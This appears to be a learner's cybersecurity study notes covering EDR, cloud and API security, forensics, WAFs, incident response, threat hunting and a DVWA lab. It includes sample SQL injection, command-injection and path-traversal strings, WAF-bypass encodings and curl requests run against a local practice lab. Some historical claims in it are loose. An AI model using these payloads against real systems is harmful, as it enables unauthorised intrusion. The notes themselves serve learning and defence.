- Privilege escalation.
- Reverse shells (like the one I built in 12.14).

### The tools
- **CrowdStrike Falcon** (industry leader).
- **SentinelOne** (AI-driven).
- **Microsoft Defender for Endpoint** (built-in).
- **Carbon Black**.
- **Wazuh** (open-source HIDS).

### Real commands I ran
- `ps aux | head -10`

### Things I saw
- `bash`, `sshd`, `ps`, `head` (all normal).
- No malicious processes.
- An EDR would flag a reverse shell, crypto miner, or ransomware behavior.

### My own words (locked in)
- Endpoint = the device. The final battleground.
- Antivirus = signatures (known malware).
- EDR = behavior (new malware) + response.
- EDR records everything (processes, network, files).
- EDR kills the process, quarantines the file, isolates the machine.
- Reverse shells (like my mini-msf) are caught by EDR.
- Ransomware is caught by EDR (mass file encryption).
- Fileless malware is caught by EDR (in-memory behavior).
- Antivirus alone is a 1990s shield. EDR is 2026.
- Colonial Pipeline 2021 = $4.4M ransom due to missing endpoint protection.

### Connection to other topics
- 12.19 (Blue Team) — the SOC uses EDR.
- 12.21 (IDS/IPS) — network detection vs endpoint detection.
- 8.5 (Network Security) — the perimeter vs the endpoint.
- 12.14 (Exploitation) — the reverse shell EDR would catch.
- 12.16 (Network Attacks) — the MITM the endpoint can detect.
- 12.15 (Web Hacking) — the payload EDR would block.
- 12.20 (SIEM) — EDR feeds logs to the SIEM.

## 12.34 Cloud Security — Phase B DONE ✅

Understood the Shared Responsibility Model.
Learned IAM Least Privilege and the 3 most common cloud misconfigurations.
Wrote a professional cloud security audit framework.

### The Shared Responsibility Model
- **Cloud Provider (AWS/Azure):** Secures the physical building (servers, power, cables).
- **Customer (You):** Secures what's inside (passwords, code, settings, data).
- **Rule:** If AWS's data center catches fire = AWS's fault. If a hacker steals data because you used "123456" = your fault.

### IAM (Identity and Access Management)
- **What it is:** System that decides who can do what in the cloud.
- **Rule:** Least Privilege. Give the absolute minimum permissions needed.
- **Components:** Users, Groups, Roles, Policies.

### The 3 most common misconfigurations
1. **Public Storage Buckets** (S3, Blob): Leaving storage open to the public internet.
2. **Overly Permissive IAM**: Giving `AdministratorAccess` because it's easier.
3. **Exposed Cloud Credentials**: Hardcoding keys in public GitHub repos.

### How to fix them
1. **Storage:** Block all public access by default. Use private networks.
2. **IAM:** Least Privilege. Roles attached to groups, not individuals. Enable MFA.
3. **Credentials:** Never hardcode. Use Environment Variables or Secrets Manager. Enable GitHub secret scanning. Rotate keys.

### Real commands I ran
- (conceptual, no commands)

### Things I saw
- The IAM policy format (`Effect`, `Action`, `Resource`).
- An example of least privilege: only `s3:GetObject` on one bucket.

### My own words (locked in)
- Cloud security is 90% about not leaving the door open.
- AWS secures the building. You secure the data.
- IAM = who can do what. Least privilege = only what's needed.
- Public S3 bucket = the #1 cloud breach cause.
- Hardcoded keys on GitHub = the #2 cause.
- Use Secrets Manager, not `.env` in production.
- Enable MFA on all cloud accounts.
- CloudTrail logs every API call.
- Capital One 2019: SSRF + over-permissive IAM + S3 = 106M records leaked.
- The cloud is not insecure. Misconfigurations are.

### Connection to other topics
- 7.10 (Cloud Platforms) — the providers.
- 8.10 (Secure API) — IAM is API security.
- 7.13 (Environment Management) — secrets, `.env`, `.gitignore`.
- 12.26 (Forensics) — CloudTrail logs are evidence.
- 12.31 (OWASP) — A05 (Security Misconfiguration).
- 12.15 (Web Hacking) — SSRF led to Capital One breach.
- 7.11 (Kubernetes) — Kubernetes secrets are similar to IAM.

## 12.33 API Security — Phase B DONE ✅

Exploited BOLA (Broken Object Level Authorization) on pos-lab.
Tested rate limiting in vulnerable and secure mode.

### The OWASP API Top 10 (2023)
1. **BOLA** (Broken Object Level Authorization) — the #1 API threat. Changing IDs to access other users' data.
2. **Broken Authentication** — weak secrets, no MFA, no rate limiting.
3. **Broken Object Property Level Authorization** — mass assignment, excessive data exposure.
4. **Unrestricted Resource Consumption** — no rate limits, no pagination caps.
5. **Broken Function Level Authorization** — accessing admin endpoints as a normal user.
6. **Unrestricted Access to Sensitive Business Flows** — no limits on checkout, password reset.
7. **SSRF** — the API fetches user-supplied URLs.
8. **Security Misconfiguration** — missing headers, CORS wildcard, verbose errors.
9. **Improper Inventory Management** — old API versions still active.
10. **Unsafe Consumption of APIs** — trusting third-party responses without validation.

### The difference: IDOR, BOLA, Broken Access Control
- **Broken Access Control** = the OWASP A01 category. The big umbrella.
- **IDOR** = the web version (changing ID in a URL).
- **BOLA** = the API version (changing ID in an API endpoint).
- **They are the same flaw.** Just different contexts.

### Real commands I ran
- `curl -s -b ~/seller_cookies.txt http://127.0.0.1:3001/api/users/1` → exposed the boss's data (BOLA).
- `for i in {1..10}; do curl ... /api/auth/login ... done` → 10x 401 (no rate limit).
- In secure mode:
  - `/api/v1/users/1` → `403 Forbidden` (BOLA blocked).
  - `/api/v1/auth/login` → `429` after 5 attempts (rate limit enforced).

### Things I saw
- Vulnerable mode: seller accessed boss's data (IDOR/BOLA).
- Vulnerable mode: 10 login attempts, no rate limit.
- Secure mode: seller got `403 Forbidden` on boss's data.
- Secure mode: `429 Too Many Requests` after 5 failed logins.
- Secure mode requires `/api/v1/` (API versioning).

### My own words (locked in)
- BOLA = the API version of IDOR.
- Broken Access Control = the category. IDOR and BOLA are two forms of it.
- The fix for BOLA: check ownership on the server.
- The fix for rate limiting: `429` after N attempts.
- API versioning (`/api/v1/`) makes the fix clean.
- The UI is not the API. Anyone can call the API with `curl`.
- The #1 API threat is BOLA (changing IDs).
- The #2 threat is broken authentication.
- Rate limiting stops brute force.
- Parler 2021: 70TB leaked via BOLA.
- Capital One 2019: SSRF + IAM + S3.

### Connection to other topics
- 8.10 (Secure API Design) — the theory.
- 12.15 (Web Hacking) — SQLi, XSS (the attack surface).
- 12.34 (Cloud Security) — the cloud where the API runs.
- 8.9 (Rate Limiting) — the defense.
- 8.8 (Auth Attacks) — the brute force.
- 5.1 (Backend) — the API backend.
- 12.15 (Web Hacking) — the attacker's perspective.
- 12.31 (OWASP) — A01 Broken Access Control.

### The exact code that controls BOLA (in pos-lab)
The authorization logic is in `canSeeUser(viewer, target)`:

function canSeeUser(viewer, target) {
  if (viewer.id === target.id) return true;                 // self
  if (viewer.role === 'boss') return true;                  // boss sees all
  if (viewer.role === 'manager' && viewer.shop_id === target.shop_id) return true; // same shop
  return false;
}

- If `vuln('PROD-03')` is true (vulnerable mode), this function is never called.
- If `vuln('PROD-03')` is false (secure mode), the function runs and blocks unauthorized access.

### The 4 lines of the security policy
1. Self → allow.
2. Boss → allow (sees all).
3. Manager → allow (same shop only).
4. Everyone else → deny (403 Forbidden).

## 12.28 Memory Forensics — Phase B DONE ✅

Understood why RAM is critical for forensics.
Saw the live state that a memory dump would capture.

### Core concepts
- **Memory forensics** = analyzing RAM of a live or crashed system.
- **Why RAM matters:**
  - Running processes (malware is executing).
  - Network connections (reverse shell).
  - Passwords/encryption keys.
  - Fileless malware (never touches disk).
  - Command history.
- **Order of volatility:** CPU registers → RAM → Swap → Disk.
- **Capture RAM first.** If you shut down, it's gone.

### The tools
- **Windows:** `winpmem`, `DumpIt`.
- **Linux:** `LiME` (Linux Memory Extractor).
- **Analysis:** `Volatility` (industry standard), `Rekall`.

### What Volatility can extract
- `pslist` — running processes.
- `netscan` — open connections.
- `cmdline` — command-line arguments.
- `hashdump` — password hashes.
- `malfind` — hidden malware processes.

### Real commands I ran
- `ps aux | head -10` → saw the live processes.
- `netstat -tuln` (failed: Android sandbox).
- `cat /proc/net/tcp` (permission denied).

### Things I saw
- `bash`, `sshd`, `ps`, `head` (normal processes).
- No malicious processes (because we didn't run one).
- If a reverse shell were running, it would show as `python3` with a connection to port 4444.

### My own words (locked in)
- RAM is volatile. Power off = evidence gone.
- Memory forensics captures the live state (processes, connections, keys).
- Fileless malware lives only in RAM.
- Capture RAM first (order of volatility).
- Volatility is the standard analysis tool.
- The reverse shell from 12.14 would be visible in RAM.
- WannaCry was stopped by memory forensics (kill-switch domain).
- A memory dump is a snapshot of the entire RAM.
- If you reboot, the malware might not come back (if it was fileless), but the evidence is gone too.

### Connection to other topics
- 12.26 (Forensics Basics) — order of volatility.
- 12.27 (Disk Forensics) — disk vs RAM.
- 12.14 (Exploitation) — the reverse shell lives in RAM.
- 12.22 (Endpoint Security) — EDR monitors RAM.
- 12.19 (Blue Team) — incident response captures RAM.
- 7.5.3 (Memory Management) — how RAM works.

## 12.29 Network Forensics — Phase B DONE ✅

Captured live network traffic with nc.
Understood PCAP, Wireshark, and what to look for in network evidence.

### Core concepts
- **Network Forensics** = capturing and analyzing network traffic.
- **PCAP** = Packet Capture file. Every packet that crossed the network.
- **Live capture** is critical. The network does not store packets. If you don't capture it live, it's gone.
- **Encrypted traffic (HTTPS):** You see the connection but not the content.
- **Tools:** tcpdump, Wireshark, tshark, Zeek, NetworkMiner.

### What a PCAP shows
- **5-tuple:** Source IP, source port, dest IP, dest port, protocol.
- **Payload:** HTTP requests (if unencrypted).
- **Timing:** When packets were sent.
- **Volume:** How much data was transferred.

### The attack signatures
- **Port scan:** Many SYN packets to different ports.
- **Brute force:** Many login attempts.
- **SQL injection:** `' OR 1=1` in the request body (if HTTP).
- **Data exfiltration:** Large outbound transfer.
- **C2 beaconing:** Regular connections to the same suspicious domain.
- **DNS tunneling:** Large/weird DNS queries.

### Real commands I ran
- `nc -lvnp 8888`
- `curl -s http://127.0.0.1:8888/test`

### Things I saw
- `Ncat: Connection from 127.0.0.1:37846.`
- `GET /test HTTP/1.1`
- `Host: 127.0.0.1:8888`
- `User-Agent: curl/8.22.0`

### My own words (locked in)
- Network forensics = the traffic camera.
- PCAP = the recording of every packet.
- If you don't capture live, it's gone.
- HTTPS hides the payload but not the connection.
- Wireshark is the GUI tool. tcpdump is the CLI tool.
- Attack signatures: port scan, brute force, SQLi, data exfiltration, C2.
- Sony Pictures 2014 was solved via network forensics.
- The PCAP is admissible in court (chain of custody, 12.26).

### Connection to other topics
- 12.16 (Network Attacks) — what the PCAP records.
- 12.26 (Forensics Basics) — chain of custody.
- 12.27 (Disk Forensics) — disk vs network evidence.
- 12.28 (Memory Forensics) — RAM vs network evidence.
- 12.20 (SIEM) — SIEM uses network logs.
- 12.21 (IDS/IPS) — IDS detects what the PCAP records.
- 7.5 (Networking) — TCP/IP, ports, protocols.
- 12.15 (Web Hacking) — the payloads in the PCAP.

## 12.30 Mobile Forensics — Phase B DONE ✅

Understood mobile forensics. Found the SQLite databases on my own phone.
Completed Module 5 (Digital Forensics).

### Core concepts
- **Mobile Forensics** = extracting and analyzing data from a phone.
- **Why it's hard:** Encryption, lock screen, anti-forensics apps, lockdown.
- **3 types of extraction:**
  1. **Logical:** Uses OS backup/ADB (fast, incomplete).
  2. **File System:** Needs root/jailbreak (more complete).
  3. **Physical:** Bit-for-bit copy (most complete, needs Cellebrite/Oxygen).

### The tools
- **Cellebrite UFED** (industry standard, police use).
- **Oxygen Forensic Detective.**
- **Magnet AXIOM.**
- **ADB** (free, needs USB debugging).

### What investigators find
- **Messages:** WhatsApp, SMS, Telegram, Signal (SQLite `msgstore.db`).
- **Call logs:** who, when, how long.
- **Location history:** Google Maps timeline, GPS.
- **Photos:** EXIF data (GPS, timestamp, device).
- **Browser history:** search queries, visited sites.
- **App data:** SQLite databases.
- **Deleted data:** recoverable from SQLite.

### Real commands I ran
- `ls -la ~/`
- `find ~/ -name "*.db" 2>/dev/null`

### Things I saw
- `pos-lab/data/pos_backup.db`
- `pos-lab/db/pos.db`
- `pos-lab/backups/pos-2026-10-11T16-50-17.db`
- `pos-lab/practice.db`
- `vulnshop/vulnshop.db`
- `message.sig`, `message.txt`, `logs/`, `master/`
- These are the files a forensic investigator would extract.

### My own words (locked in)
- Mobile forensics = reading the digital diary.
- Logical extraction = OS backup (limited).
- Physical extraction = bit-for-bit (complete).
- SQLite databases are the goldmine (messages, app data).
- Deleted rows in SQLite are recoverable.
- Cellebrite is the industry standard.
- FBI vs Apple 2016: $1M to unlock an iPhone.
- Chain of custody applies to phones too.
- The phone must be bagged (Faraday bag) to block network access.
- Module 5 (Digital Forensics) is complete.

### Connection to other topics
- 12.26 (Forensics Basics) — order of volatility.
- 12.27 (Disk Forensics) — deleted files recoverable.
- 12.28 (Memory Forensics) — RAM evidence.
- 12.29 (Network Forensics) — PCAP evidence.
- 6.1 (Databases) — SQLite is the mobile database.
- 12.40 (Reporting) — documenting the evidence.
- 12.37 (Cyber Laws) — legal search and seizure.

## 12.32 Web Application Firewall (WAF) — Phase B DONE ✅

Understood WAFs. Tested SQLi in vulnerable vs secure mode.

### Core concepts
- **WAF** = Web Application Firewall.
- It inspects **HTTP content** (URL, body, headers), not just ports.
- **Firewall** = checks the port (80 open = allow).
- **WAF** = checks the payload (`' OR 1=1` = block).
- It sits in front of the server (Cloudflare, ModSecurity, AWS WAF).

### What a WAF blocks
- SQL injection (`' OR 1=1`, `UNION SELECT`, `SLEEP(5)`).
- XSS (`<script>`, `onerror=`).
- Command injection (`; rm -rf /`, `| cat`).
- Path traversal (`../../etc/passwd`).
- Malicious bots (`sqlmap`, `nmap` User-Agents).
- DDoS (rate limiting at the edge).

### What a WAF does NOT block
- Logic bugs (negative quantity, SALE-02).
- BOLA/IDOR (changing `/users/1` to `/users/2`).
- Business logic flaws.
- Authenticated attacks.

### How to bypass a WAF (Conceptual)
- **Encoding:** `%27%20OR%201%3D1%20--`
- **Case variation:** `SeLeCt`
- **Comments:** `SEL/**/ECT`
- **Alternative syntax:** `OR 'a'='a'`
- **IP rotation:** proxy/VPN

### Real commands I ran
- `./mode.sh vuln` → started vulnerable mode.
- `curl .../api/products?search=%27%20OR%201%3D1%20--` → returned 5 products.
- `./mode.sh secure` → started secure mode.
- `curl .../api/products?search=...` → `{"ok":false,"error":"Unversioned API is deprecated."}`

### Things I saw
- Vulnerable mode: SQLi payload worked (5 products).
- Secure mode: the request was rejected before the SQLi was processed.
- The API versioning (`/api/v1/`) acts like a WAF rule (rejects malformed requests).

### My own words (locked in)
- WAF = reads the HTTP content, not just the port.
- Firewall = bouncer at the door. WAF = security scanner.
- WAFs block known patterns (SQLi, XSS, command injection).
- WAFs do NOT block logic bugs or BOLA.
- A WAF is a mitigation, not a fix. The real fix is secure code.
- WAFs must be tuned (false positives vs false negatives).
- Capital One 2019: WAF was misconfigured (monitor mode, not block mode).
- API versioning can act like a WAF (rejects unversioned requests).
- Bypass techniques: encoding, case, comments, alternative syntax.

### Connection to other topics
- 8.5 (Network Security) — firewall vs WAF.
- 12.15 (Web Hacking) — the payloads the WAF blocks.
- 12.21 (IDS/IPS) — network-level vs application-level detection.
- 12.33 (API Security) — the API versioning that acted as a WAF.
- 12.34 (Cloud Security) — Cloudflare WAF, AWS WAF.
- 12.31 (OWASP) — A03 Injection (what WAFs block).
- 12.30 (Mobile Forensics) — Module 5 complete.

## 12.23 Firewall Rules & Network Defense — Phase B DONE ✅

Wrote and tested firewall rules with iptables in the Codespace.
Blocked an IP, verified the rule, then removed it.

### Core concepts
- **Firewall rules** = allow/deny conditions for network traffic.
- **Default Deny:** block everything, allow only what's needed.
- **Least Privilege:** open only the ports that are necessary.
- **DOCKER-USER chain** = the custom chain for Docker iptables rules.

### The 4 types of rules
1. **IP-based:** block/allow specific IPs.
2. **Port-based:** allow port 80/443, block port 22 from the internet.
3. **Protocol-based:** allow TCP/UDP, block ICMP.
4. **Rate-based:** limit connections per second.

### The tools
- **iptables** (classic Linux).
- **nftables** (modern replacement).
- **ufw** (Uncomplicated Firewall).
- **firewalld** (Red Hat/CentOS).
- **Cloud Security Groups** (AWS/Azure/GCP).

### Real commands I ran
- `sudo iptables -L -n` → saw the chains (INPUT, OUTPUT, FORWARD, DOCKER-USER).
- `sudo iptables -I DOCKER-USER -s 45.33.12.99 -j DROP` → added the block rule.
- `sudo iptables -L DOCKER-USER -n` → confirmed the rule was there.
- `sudo iptables -D DOCKER-USER -s 45.33.12.99 -j DROP` → removed the rule.
- `sudo iptables -L DOCKER-USER -n` → confirmed the chain was empty.

### Things I saw
- The `INPUT` chain had `policy ACCEPT` (everything allowed).
- The `DOCKER-USER` chain is where custom rules go.
- The block rule showed `DROP -- 45.33.12.99 0.0.0.0/0`.
- After deleting, the chain was empty.

### My own words (locked in)
- Block the attacker's IP, not the port.
- If you close the port, you lock yourself out.
- Default Deny = block everything, allow only what's needed.
- `iptables -A` appends. `-I` inserts at the top. `-D` deletes.
- `-j DROP` silently drops the packet. `-j ACCEPT` allows it.
- Docker creates the `DOCKER-USER` chain for custom rules.
- Mirai botnet (2016): 100,000 IPs, one rule wasn't enough.
- The 4 layers: network firewall → WAF → IDS/IPS → Zero Trust.
- Always remove temporary rules after the attack stops.
- Never close SSH from everywhere. Allow only your IP.

### Connection to other topics
- 8.5 (Network Security) — the concept.
- 12.21 (IDS/IPS) — the detection layer.
- 12.32 (WAF) — the HTTP layer.
- 8.11 (Zero Trust) — the modern model.
- 12.16 (Network Attacks) — what the firewall blocks.
- 7.5.4 (File Permissions) — same "least privilege" concept for files.
- 7.9 (Nginx) — Nginx sits behind the firewall.
- 12.19 (Blue Team) — the SOC watches the firewall logs.


## 12.35 Container & Kubernetes Security — Phase B DONE ✅

Understood container and Kubernetes security.
Audited a Dockerfile and fixed the vulnerabilities.

### The 4 container risks
1. **Container escape:** break out of the container to the host.
2. **Vulnerable images:** old libraries with CVEs.
3. **Secrets in images:** hardcoded API keys.
4. **Privileged containers:** `--privileged` = root on host.

### The 5 container defenses
1. Use minimal images (`alpine`, `distroless`).
2. Run as non-root (`USER node`).
3. Scan images (`trivy`, `docker scan`).
4. Never use `--privileged`.
5. Never hardcode secrets.

### The 5 Kubernetes defenses
1. RBAC (least privilege).
2. Pod Security Standards.
3. Network Policies.
4. Secrets Management (Kubernetes Secrets or Vault).
5. Audit Logs (every API call).

### The vulnerable Dockerfile
```dockerfile
FROM node:20
WORKDIR /app
COPY . .
RUN npm install
EXPOSE 3000
CMD ["node", "server.js"]

## Mock incident — brute-force → admin compromise

### Timeline (from incident.log)
- 03:12:01 → 03:13:44: ~25 LOGIN_FAIL for admin from 203.0.113.45
- 03:13:45: LOGIN_SUCCESS admin from 203.0.113.45  ← breach
- 03:20:00: contained (disabled + IP blocked)
- 11:45:20: real admin LOGIN_SUCCESS from 192.168.1.2 (unaware)

### Detection
grep "LOGIN_SUCCESS" incident.log
→ found attacker's success at 03:13:45
→ real admin logged in 8.5h later, unaware

### Containment (done right)
- 3a: identified admin activity (only 2 successes — attacker + real admin)
- 3b: blocked 203.0.113.45 → blocked_ips.txt
- 3c: disabled admin (not deleted) → actions.log
- 3d: noted "DISABLED (not deleted) — preserved for forensics"

### Incident report
- Summary, root cause, what went well, what went wrong, actions
- Root cause: no rate limit / lockout on /admin login
- Actions: rate limit, MFA, alert on new-IP login, update playbook

### Lesson
- Alert ≠ incident. Confirmed impact = incident.
- Investigate before you block. Blocking can destroy evidence.
- Disable, don't delete. Attacker can't act; you keep proof.
- Dwell time = how long attacker is inside. Yours: 6 min to contain, 8.5h to notice.
- Lessons Learned is the vaccine.

## 12.24 Incident Response — Phase B DONE ✅

Ran a mock incident: brute-force on /admin succeeded, attacker got in at 03:13.
Walked the 6-stage IR lifecycle. Contained within 6 minutes. Wrote an incident report.

### Core concepts
- **Event** = anything that happens.
- **Alert** = a rule fired because an event matched a pattern.
- **Incident** = confirmed impact (breach, data loss, service down).
- **IR lifecycle:** Preparation → Detection & Analysis → Containment → Eradication → Recovery → Lessons Learned.
- **Dwell time** = how long the attacker is inside before containment.
- **Containment** = stop the bleeding, without destroying evidence.
- **Disable, don't delete.** Deleting tips off the attacker and destroys forensics.
- **Playbook** = pre-written steps for a known incident type.
- **Chain of custody** = documented proof that evidence wasn't tampered with.
- **Post-mortem** = blameless review after the incident.

### The 3AM response order
1. **Investigate** — is the attacker still in? Did any login succeed?
2. **Preserve** — don't delete, don't reboot, don't wipe logs.
3. **Contain** — disable account, block IP, kill sessions.
4. **Eradicate** — patch the hole, remove backdoors, rotate creds.
5. **Recover** — restore access, monitor for re-entry.
6. **Learn** — update the playbook.

### The drill (what I actually ran)
- Wrote incident.log (200 failed logins + 1 success from 203.0.113.45)
- grep "LOGIN_SUCCESS" → found the breach at 03:13:45
- Blocked IP (blocked_ips.txt)
- Disabled admin (actions.log) — not deleted
- Noted "preserved for forensics"
- Wrote incident-report.md with root cause + actions

### Things I saw
- The attacker had 8.5 hours of access before the real admin noticed.
- Deleting the account would have destroyed proof AND tipped the attacker.
- The real admin logged in normally at 11:45 — no idea anything happened.
- The root cause wasn't the attack — it was the **missing lockout**.

### My own words (locked in)
- Event → alert → incident. Only confirmed impact makes it an incident.
- Investigate before you block. Blocking can destroy evidence.
- Disable, don't delete. Attacker can't act; you keep proof.
- Dwell time matters. 6 min containment is good. 8.5h to notice is bad.
- Lessons Learned is the vaccine — one incident becomes permanent defenses.

### Connection to other topics
- 8.9 (Rate Limiting) — the missing control that let this happen.
- 12.19 (Blue Team) — you just played blue team.
- 12.20 (SIEM) — how the alert fires.
- 12.21 (IDS/IPS) — the IP block.
- 12.22 (Endpoint Security) — the account disable.
- 12.23 (Firewall Rules) — where IP blocks live.
- 12.25 (Threat Hunting) — next topic, proactive IR.
- 12.40 (Reporting) — the incident report.
## Threat hunt — hidden admin login

### Setup
- auth.log with 30 lines:
  - Normal: wanjiku/otieno/amina/admin from 192.168.1.x, 08:00–18:00
  - One late: admin @ 22:45 from 192.168.1.2
  - Anomaly: admin @ 02:47 from 203.0.113.99
  - Outlier: backup user from 45.33.12.7 (once)

### Baseline (before hunting)
grep -o "ip=[0-9.]*" auth.log | sort | uniq -c | sort -rn
→ 192.168.1.5 (8), .8 (7), .12 (7), .2 (6)
→ outliers: 45.33.12.7 (1), 203.0.113.99 (1)

grep -o "user=[a-z]*" auth.log | sort | uniq -c | sort -rn
→ wanjiku (8), otieno (7), amina (7), admin (7)
→ outlier: backup (1)

### The anomaly
nl -ba auth.log | grep "02:47"
29  2026-11-03 02:47:33 LOGIN_SUCCESS user=admin ip=203.0.113.99

Three things wrong together:
- Time: 02:47 (outside admin's 08:00–18:00 baseline)
- IP: 203.0.113.99 (never seen, not in 192.168.1.x)
- User: admin (privileged)

### Why no alert fired
- No rule for "admin login from new IP"
- No rule for "login outside business hours"
- SIEM only alerts on FAILED login bursts (brute force)
- This was ONE successful login

### Confidence: Medium
- Need: geolocation of IP, post-login activity, whether real admin's IP logged in nearby

### Lesson
- Hunting = proactive, hypothesis-driven, baseline-first
- IOC = fact (IP). TTP = behaviour (login at odd hour from new IP)
- A single anomaly ≠ incident. It's a thread to pull.
- "Maybe" is the hunter's honest word.
- Every hunt that finds something becomes a new alert rule.

## 12.25 Threat Hunting — Phase B DONE ✅

Hunted a hidden anomaly in auth.log: admin login at 02:47 from a new IP.
No alert fired. Found it by comparing against the baseline.

### Core concepts
- **Threat hunting** = proactively searching for threats that alerts missed.
- **Alerting** = reactive, rule-based. **Hunting** = proactive, hypothesis-based.
- **Baseline** = what normal looks like. You need it before you can spot abnormal.
- **Hypothesis** = "I think an attacker could do X." Then hunt for evidence.
- **IOC** (Indicator of Compromise) = a fact (IP, hash, domain). Cheap to change.
- **TTP** (Tactics, Techniques, Procedures) = behaviour. Expensive to change.
- **MITRE ATT&CK** = catalog of attacker techniques. Hunt TTPs, not just IOCs.
- **Confidence levels:** Low → Medium → High → Confirmed. Not binary.
- **Hunting loop:** Hypothesis → Data → Hunt → Analyze → Refine → Repeat.
- **Every find becomes a new alert rule.**

### Hunting vs alerting
| | Alert | Hunt |
|---|-------|------|
| Trigger | Rule fires | You form a hypothesis |
| Mode | Reactive | Proactive |
| Finds | Known-bad | Unknown / hidden |
| Result | Response | New rule or new hypothesis |

### The drill (what I actually ran)
- Wrote auth.log (30 lines: normal + anomaly + outlier)
- Baselined IPs: 192.168.1.5/.8/.12/.2 are normal
- Baselined users: wanjiku/otieno/amina/admin are normal
- Anomaly: line 29 — admin @ 02:47 from 203.0.113.99
- Outlier: backup user from 45.33.12.7 (1 login)

### Things I saw
- The anomaly had THREE things wrong together (time, IP, user) — no single one is enough.
- No rule fires on a single successful login.
- "Maybe the admin changed IP" is a legitimate counter-argument — confidence is Medium, not High.
- `backup` from an external IP is a second thread worth pulling.
- The hunter's job is to raise confidence before declaring an incident.

### My own words (locked in)
- Investigate strange behaviour not normally happening.
- You can't spot abnormal without knowing normal (baseline).
- One anomaly ≠ incident. It's a thread.
- "Maybe" is the hunter's honest word.
- IOC = fact. TTP = behaviour. Hunt TTPs.
- Every hunt that finds something becomes a new alert rule.

### Connection to other topics
- 12.19 (Blue Team) — hunting is a blue-team activity.
- 12.20 (SIEM) — where the logs live.
- 12.21 (IDS/IPS) — what did and didn't alert.
- 12.24 (Incident Response) — hunting feeds IR.
- 8.5 (Network Security) — baselining network traffic.
- 7.12 (Monitoring) — logs and metrics.

## Threat model — Mini Pos-Lab

### Assets
- Customer data (names, phones) — privacy
- Order data — business integrity
- Admin credentials — access control
- Payment secrets (HMAC key) — money movement
- The database itself — all of the above

### Trust boundaries
1. Browser → Web Server (untrusted HTTP → trusted app)
2. Web Server → Database (trusted backend → DB)
3. Payment Provider → Webhook (external → internal, HMAC-verified)
4. Admin Browser → Admin Panel (higher privilege)
5. Web Server → File System (logs, uploads)

### STRIDE threats (per boundary)

Browser → Web Server:
- Spoofing: fake JWT / stolen session cookie
- Tampering: modified request body (qty, price)
- Repudiation: user denies placing an order
- Info disclosure: error messages leak paths
- DoS: request flood
- Elevation: user hits /admin

Web Server → Database:
- Tampering: SQL injection
- Repudiation: no audit log
- Info disclosure: DB dump leaks all
- DoS: expensive queries
- Elevation: SQLi reads admin table

Payment Provider → Webhook:
- Spoofing: fake webhook calls
- Tampering: payload modified in transit
- Repudiation: provider denies sending
- Info disclosure: webhook leaks payment details
- DoS: flood webhook endpoint

Admin Browser → Admin Panel:
- Spoofing: session hijacking
- Elevation: IDOR / broken access control
- Info disclosure: admin sees data they shouldn't

### Current controls
- HMAC on webhook (5.15)
- Idempotency (5.15)
- JWT/session on browser (5.6)
- Input validation (5.7)
- Prepared statements (blocks SQLi)
- Password hashing (bcrypt/scrypt)
- CORS policy
- Rate limiting: NOT YET IMPLEMENTED (known gap — see 8.9)

### Proposed architecture change

Biggest weakness: DB directly reachable from web server. If RCE (VULN 6 in pos-lab), attacker reaches the DB with admin-level rights. No network separation.

Before:
## 12.36 Secure Architecture — Phase B DONE ✅

Threat-modeled the Mini Pos-Lab from Part 6 using STRIDE.
Identified trust boundaries, assets, threats, existing controls, and one
architecture change that reduces blast radius: private subnet + least privilege.

### Core concepts
- **Trust boundary** = where data crosses from less-trusted to more-trusted.
  Each boundary needs its own verification (JWT, HMAC, network ACL).
- **Blast radius** = how much damage one compromise causes.
  Goal: shrink it with segmentation and least privilege.
- **Defense in depth** = many independent layers (if one fails, next catches).
- **Least privilege** = each component has minimum permissions needed.
- **Fail-safe defaults** = on error, deny (not allow).
- **Secure defaults** = new users/accounts get minimum permissions.
- **Zero trust** = verify every request, even from inside the network.
- **Segmentation** = isolate systems so compromise of one ≠ compromise of all.
- **STRIDE** = Spoofing, Tampering, Repudiation, Information disclosure,
  Denial of service, Elevation of privilege.
- **Secure architecture in one line:** "if they get in, they can't get far."

### The drill (what I actually did)
- Listed 5 assets with privacy/business reasons
- Listed 5 trust boundaries (added admin panel + file system)
- Applied STRIDE per boundary (not just a generic list)
- Listed 8 current controls, flagged rate limiting as a known gap
- Proposed: move DB to private subnet + least-privilege app DB user
- Wrote the blast-radius sentence in own words

### Things I saw
- The DB directly reachable from the web server is the biggest weakness.
- If RCE (VULN 6 in pos-lab) → attacker reaches DB with admin rights.
- Private subnet + least-privilege user = attacker gets trapped.
- Naming a known gap (rate limiting) makes the threat model useful, not weaker.
- A threat model that claims "everything covered" is a lie.

### My own words (locked in)
- Trust boundary = where trust changes. Each needs its own verification.
- Blast radius = how much damage one break-in causes.
- Defense in depth = many layers. Least privilege = minimum permissions.
- Secure architecture = "if they get in, they can't get far."
- Honest gaps > fake completeness.

### Connection to other topics
- 8.1 (Web Security) — the threats per boundary.
- 8.4 (Secure Coding) — input validation, prepared statements.
- 8.10 (Secure API) — the webhook boundary.
- 12.2 (CIA Triad) — confidentiality/integrity/availability as asset goals.
- 12.19 (Blue Team) — designing for defense.
- 12.34 (Cloud Security) — private subnets, IAM.
- 12.35 (Container/K8s Security) — segmentation at the pod level.
- 12.24 (Incident Response) — blast radius reduces incident severity.
- 7.5.7 (System Design) — the architecture side.


**`NOTES/12-cybersecurity.md`:**

```markdown
## 12.41 Setting Up Your Hacking Lab — Phase B DONE ✅

Built a legal hacking lab using GitHub Codespaces and Docker.
Exploited SQL injection on DVWA and analyzed the vulnerable PHP code.

### Core concepts
- **Hacking Lab** = isolated environment with explicit permission to break things.
- **Legality:** Never test on systems you don't own or have written permission for. It's a crime (Cybercrimes Act).
- **DVWA** = Damn Vulnerable Web Application. Intentionally insecure for practice.
- **Codespaces + Docker** = a lightweight, cloud-based lab you can run from a phone.
- **The exploit cycle:** Setup → Recon → Exploit → Analyze Code → Patch.

### The drill (what I actually did)
- Ran DVWA in a Codespace container (`docker run -d -p 8080:80 vulnerables/web-dvwa`).
- Exposed port 8080 publicly via GitHub Codespaces.
- Logged in (`admin`/`password`), reset the database, set security to Low.
- Executed SQL injection: `1' OR '1'='1` → dumped all users.
- Inspected the PHP source: found `$query = "SELECT ... WHERE user_id = '$id';"`.
- Identified the fix: prepared statements (`bind_param`).

### Things I saw
- The payload returned 5 users instead of 1.
- The vulnerable code concatenated `$id` directly into the query.
- The fix is to use a placeholder (`?`) so the input is treated as data.

### My own words (locked in)
- Hacking without permission = unethical hacking.
- A lab is a safe training ground.
- SQL injection happens when input is pasted into a query.
- Prepared statements kill SQL injection.
- Seeing the code makes the vulnerability real.

### Connection to other topics
